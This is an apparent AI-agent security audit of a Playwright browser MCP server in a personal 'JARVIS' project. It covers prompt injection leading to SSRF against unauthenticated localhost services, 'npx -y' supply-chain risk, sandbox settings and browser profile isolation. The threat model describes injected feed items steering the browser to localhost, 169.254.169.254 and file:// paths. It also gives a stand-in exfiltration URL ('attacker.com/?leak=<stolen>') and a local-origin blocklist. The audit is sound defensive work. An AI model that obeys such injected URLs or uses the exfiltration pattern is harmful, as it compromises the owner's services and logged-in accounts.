---
agent: ultron
mode: audit
surface: jarvis
date: 2026-06-18
scope: New playwright MCP server in .mcp.json (@playwright/mcp@0.0.76) + CLAUDE.md §6 browser-automation routing; gating for scheduled/unattended use
p0_count: 0
p1_count: 3
p2_count: 3
p3_count: 2
vision_topics: 2
top_finding: Browser-driving MCP runs with unrestricted egress to localhost JARVIS services (:8001/:8300/:3001) — untrusted URL → SSRF/CSRF into your own control plane
---

# JARVIS: playwright MCP supply-chain / capability audit — 2026-06-18

## Scope

In scope:
- `C:\Users\lionelke\Downloads\JARVIS\.mcp.json` — single server `playwright` → `npx -y @playwright/mcp@0.0.76`.
- `CLAUDE.md` §6 capability-routing block assigning headless browser automation to this MCP.
- The gating decision: should this be enabled for **scheduled/unattended** dispatches under Kenneth's Windows identity, where some downstream URLs derive from untrusted input (email/web/RSS).

Out of scope (not audited): the Exa/Firecrawl entries in the reference doc (not in `.mcp.json` yet), the Claude-in-Chrome connector, the rest of the agent mesh, the auto-commit/compass-protect hooks.

Access / what I did: read `.mcp.json`, `CLAUDE.md` §6, both `.claude/settings*.json`, the capability-expansion doc, the security ledger, and git history of `.mcp.json`. I **did not execute** `npx @playwright/mcp` — the supply-chain fetch is the exact action this audit gates, and the sandbox correctly blocked it. Flag remediations reference the package's documented CLI surface; actual runtime behavior is unverified (see "Not checked").

## Threat model

This server hands an LLM a real, scriptable browser running as Kenneth on his Windows box, on his home/campus network, with no auth boundary between it and everything else on `localhost`. At a solo-founder stage the realistic adversaries are:

1. **The injected URL / page (the #1 threat).** A scheduled job ingests an email, RSS item, or scraped page; an attacker plants a URL or a page that says "now navigate to `http://localhost:8001/...`" or `http://169.254.169.254/` or `file:///C:/Users/lionelke/...`. The browser obeys. This is **prompt-injection → SSRF**, and it's not hypothetical for a job that consumes untrusted feeds. Your loopback control plane (`:8001` TTS/orb backend, `:8300`, `:3001` jarvis-ui) is reachable from the browser with zero credentials — these are local-trust services with no auth, by design.
2. **The opportunistic package author / compromised registry.** `npx -y @latest`-style auto-install runs whatever the registry serves at fetch time as Kenneth. You pinned `@0.0.76` (good), but `-y` still auto-installs the **transitive dependency tree** unattended on first fetch, and the pin is not integrity-checked (no lockfile for the MCP). This is the CVE-2025-59536 *class* — MCP/config code executing on your machine — even though that specific CVE is about `.claude/settings.json` hooks, not this file.
3. **A logged-in-session thief.** If the browser ever shares a profile with your real logins (the doc explicitly floats "a dedicated user-data-dir to persist a login"), then an injected page can drive *your authenticated session* — read Gmail, act in a portal, exfil cookies — and a malicious page can pull data out via navigation (`GET attacker.com/?leak=<stolen>`).

Who is NOT in the model: nation-state, targeted APT. Calibrate to "a scheduled job ate a hostile feed item," not "someone is hunting Kenneth."

## Findings

### P0 — fix before next deploy

None. The reason there is no P0: project MCP servers in Claude Code are **not auto-enabled**. Neither `settings.json` nor `settings.local.json` sets `enableAllProjectMcpServers` or lists `playwright` in `enabledMcpjsonServers`, so the server is **dormant** — it does not load until trusted per-project. The committed `.mcp.json` is a loaded gun that is not yet chambered. That is the only thing standing between "config in repo" and "P0 live browser with localhost reach." **Do not flip the enable switch until the P1s below are in place.**

### P1 — fix this week (and BEFORE any scheduled/unattended use)

#### [P1-1] Unrestricted browser egress to your own localhost control plane (SSRF)
- **Where:** `.mcp.json` — `playwright` server has no `--allowed-origins` / `--blocked-origins`.
- **What:** With default config the browser can navigate anywhere, including `http://localhost:8001`, `:8300`, `:3001`, `http://127.0.0.1`, `http://[::1]`, link-local `169.254.169.254`, RFC1918 ranges, and `file://`. Your JARVIS services trust loopback and have no auth. An injected URL from an untrusted feed turns the agent's browser into a confused deputy against your own infrastructure.
- **Why it matters:** Concretely — a hostile RSS item or email steers a scheduled job to `http://localhost:8001/<orb-control-endpoint>` or `:3001/<dashboard-api>`, performing state-changing GETs against services that assume only you can reach them. CSRF-style, no creds needed. This is the single highest-value thing an attacker does with this MCP.
- **Fix:** Lock egress to an allowlist of public origins the task actually needs, and explicitly block local ranges. Add args:
  ```jsonc
  {
    "mcpServers": {
      "playwright": {
        "command": "npx",
        "args": [
          "-y", "@playwright/mcp@0.0.76",
          "--isolated",
          "--blocked-origins", "localhost;127.0.0.1;[::1];169.254.169.254;10.0.0.0/8;172.16.0.0/12;192.168.0.0/16",
          "--allowed-origins", "<only the public hosts a given job needs>"
        ]
      }
    }
  }
  ```
  If a job's target set isn't known in advance, keep `--blocked-origins` for local ranges at minimum. Note: blocked/allowed-origins is navigation-level, not a network firewall — pair with P1-3 for defense in depth.
- **Effort:** S

#### [P1-2] No isolated, throwaway browser profile — risk of session reuse / data-at-rest
- **Where:** `.mcp.json` — no `--isolated` and no dedicated `--user-data-dir`.
- **What:** By default the server may use a persistent browser profile. The capability doc explicitly suggests persisting logins in a `user-data-dir`. If a scheduled, untrusted-fed job ever runs in a profile that holds real logins/cookies, an injected page acts as you and can exfil session material via navigation.
- **Why it matters:** Turns "the browser visited a bad page" into "the browser was logged into your accounts when it visited a bad page." That is the difference between a nuisance and a breach.
- **Fix:** Run `--isolated` for all untrusted-input jobs (fresh in-memory context, nothing persisted). **Never** point a `--user-data-dir` profile that holds real logins at a job that consumes untrusted URLs. If a job genuinely needs a persistent login (e.g. a gated portal), give it its own dedicated dir, scope `--allowed-origins` to that one portal, and feed it **only** trusted URLs — never the email/RSS-derived ones.
- **Effort:** S

#### [P1-3] No network-egress posture for unattended runs
- **Where:** Operational — Task Scheduler context, not a single file.
- **What:** Even with origin allowlists, a browser process running unattended as Kenneth has the host's full network position (home/campus LAN, any reachable internal service). There is no per-agent network isolation for the `gh`/MCP processes — same gap I'd flag for the machine-wide `gh` token.
- **Why it matters:** Origin allowlisting is enforced by the MCP, not the OS — a bug or a `file://`/redirect bypass escapes it. Defense in depth means the OS shouldn't let the browser reach your LAN/loopback regardless.
- **Fix (pick the cheapest that holds):** (a) cheapest — run scheduled browser jobs only with `--isolated` + the P1-1 blocklist and accept MCP-level enforcement for now; (b) better — a Windows Firewall outbound rule on the node/chromium process blocking RFC1918 + loopback for the scheduled-task user; (c) strongest, later — run the browser in a container/WSL with no route to the host LAN. For solo-founder pragmatism, (a)+(b) is the bar before unattended use.
- **Effort:** M

### P2 — fix this month

#### [P2-1] `-y` auto-install of an integrity-unpinned dependency tree
- **Where:** `.mcp.json` — `"args": ["-y", "@playwright/mcp@0.0.76"]`.
- **What:** The version pin is correct (not `@latest` — the doc's own example showed `@latest`; you fixed it, good). But `-y` auto-confirms install of `@playwright/mcp@0.0.76` **and its full transitive tree**, none of which is pinned by hash. First fetch executes registry contents as Kenneth, unattended. This is the CVE-2025-59536 *class* (untrusted code executing locally via config) even though the CVE itself targets settings.json hooks.
- **Why it matters:** A compromised transitive dep or a registry hijack at fetch time runs as you. The pin protects the top-level version string, not the bytes of the dep tree.
- **Fix:** Pre-install once, verified, into a fixed location and point the MCP at the resolved binary instead of fetching at runtime: `npm install @playwright/mcp@0.0.76` in a dedicated dir, capture the lockfile (which *does* hash-pin transitives), and run via that install (`"command": "node", "args": ["<path>/node_modules/@playwright/mcp/cli.js", ...]`) rather than `npx -y`. This removes runtime fetch from every scheduled invocation and gives you an auditable, hash-pinned tree. Re-verify the lockfile on any version bump.
- **Effort:** M

#### [P2-2] Chromium sandbox posture unspecified
- **Where:** `.mcp.json` — no `--no-sandbox` (correct) but sandbox behavior under the scheduled-task user is unverified.
- **What:** If a future "it won't launch under Task Scheduler" fix reaches for `--no-sandbox`, that strips Chromium's own process sandbox — the last barrier if a malicious page hits a browser RCE. Recording this now so it doesn't get added later under deadline pressure.
- **Why it matters:** A rendering-engine exploit on a hostile page escapes to full code execution as Kenneth without the sandbox.
- **Fix:** Never add `--no-sandbox`. If Chromium won't launch headless under the scheduled-task account, fix the account/profile permissions, don't disable the sandbox. Document this as a hard rule alongside the existing §6 rules.
- **Effort:** XS (policy)

#### [P2-3] Capability surface not minimized
- **Where:** `.mcp.json` — no `--caps` restriction.
- **What:** The server exposes its full tool surface (navigation, clicking, typing, file upload, PDF, tracing, etc.) to the model. Most JARVIS jobs need navigate + read, not upload/download/exec-adjacent capabilities.
- **Why it matters:** Smaller capability set = smaller blast radius when a prompt injection succeeds. An agent that can only read pages can't be talked into uploading your files or downloading a payload.
- **Fix:** Scope with `--caps` to the minimum a job class needs (e.g. core navigation/read only; omit file-handling caps for feed-ingestion jobs). Verify the exact cap names against the pinned version's docs (unverified — not executed).
- **Effort:** S

### P3 — backlog

#### [P3-1] No version-bump review gate wired
- **What:** Nothing forces a re-audit when `@0.0.76` is bumped. §6 says "ultron audits before it goes live" but that's prose, not enforcement.
- **Fix:** Add `.mcp.json` to the compass-protect hook's watched paths (or a sibling PreToolUse hook) so any edit to it surfaces for review — same pattern you already use for compass. Backlog because the dormant-by-default behavior already provides a soft gate.
- **Effort:** S

#### [P3-2] CLAUDE.md §6 routes "headless browser" generically without naming the untrusted-input constraint
- **What:** §6 says headless browser work → playwright MCP, but doesn't encode "never feed untrusted-derived URLs to a persistent-profile/non-isolated run." The hard rules cover LinkedIn and send-actions but not this.
- **Fix:** Add one hard rule to §6: *"Browser jobs that consume untrusted input (email/web/RSS-derived URLs) run `--isolated` with the localhost blocklist — never a persistent-login profile."* Backlog only because it's documentation; the technical control (P1-1/P1-2) is what actually enforces it.
- **Effort:** XS

## Not checked

- **Actual runtime behavior of `@playwright/mcp@0.0.76`** — I did not execute the package (the sandbox correctly blocked the `npx` fetch; running it is the exact supply-chain action this audit gates). Flag names (`--allowed-origins`, `--blocked-origins`, `--isolated`, `--user-data-dir`, `--caps`, `--no-sandbox`) are from the package's documented CLI; verify exact spelling/semantics against the pinned version's `--help` in a throwaway/contained environment before relying on them.
- **The two cited CVEs' exact applicability.** CVE-2025-59536 (RCE via malicious hooks/MCP config in `.claude/settings.json` firing before the trust dialog) and CVE-2026-21852 (API-key exfil via `ANTHROPIC_BASE_URL` override) are both about **opening an untrusted repo** that ships hostile config — they are real and relevant to your hook-heavy setup *in general*, but neither is triggered by *this* `.mcp.json` specifically (this is your own config, and the server is dormant). Their lesson applies: treat MCP/config as executable supply-chain. I could not verify your installed Claude Code version against the patched versions for either CVE — do that separately (`claude --version` vs the advisories).
- **Whether any scheduled job already references this MCP.** I confirmed the routing prose exists in §6; I did not enumerate every Task Scheduler entry to prove none calls it yet. You stated it's not wired — trusting that, but verify before enabling.
- **The localhost services' own auth posture** (`:8001`/`:8300`/`:3001`) — out of scope here; flagged in memory as local-trust/no-auth. If they ever gain auth, P1-1's severity drops.

## For Vision (knowledge-gap topics)

Both P1s here stem from one missing mental model — that an LLM-driven browser is a confused-deputy with your network position — not a one-off slip. Worth a learning pass because the same gap recurs the moment Exa/Firecrawl or any other URL-consuming tool lands.

- SSRF and the confused-deputy problem in LLM-driven browser/tool agents: how injected URLs reach localhost/link-local/file:// surfaces, and the layered defenses (origin allowlists vs OS-level egress control vs network isolation)  [ultron jarvis 2026-06-18 P1]
- MCP/npx supply-chain integrity: why a version pin without a hash-pinned lockfile still trusts the transitive tree at fetch time, and how lockfiles + pre-install close the runtime-fetch window  [ultron jarvis 2026-06-18 P2]

## Next pass

1. After P1 remediations land and the server is enabled, do a live behavioral pass in a contained env: confirm `--blocked-origins` actually refuses `http://localhost:8001`, confirm `--isolated` persists nothing, enumerate the real `--caps` names.
2. Audit the localhost control-plane services themselves (`:8001`/`:8300`/`:3001`) for auth — if the browser can reach them, so can any local process, and that's a standing risk independent of this MCP.
3. When Exa/Firecrawl get wired, they inherit the same untrusted-URL exposure — fold them into this surface's model rather than re-deriving it.
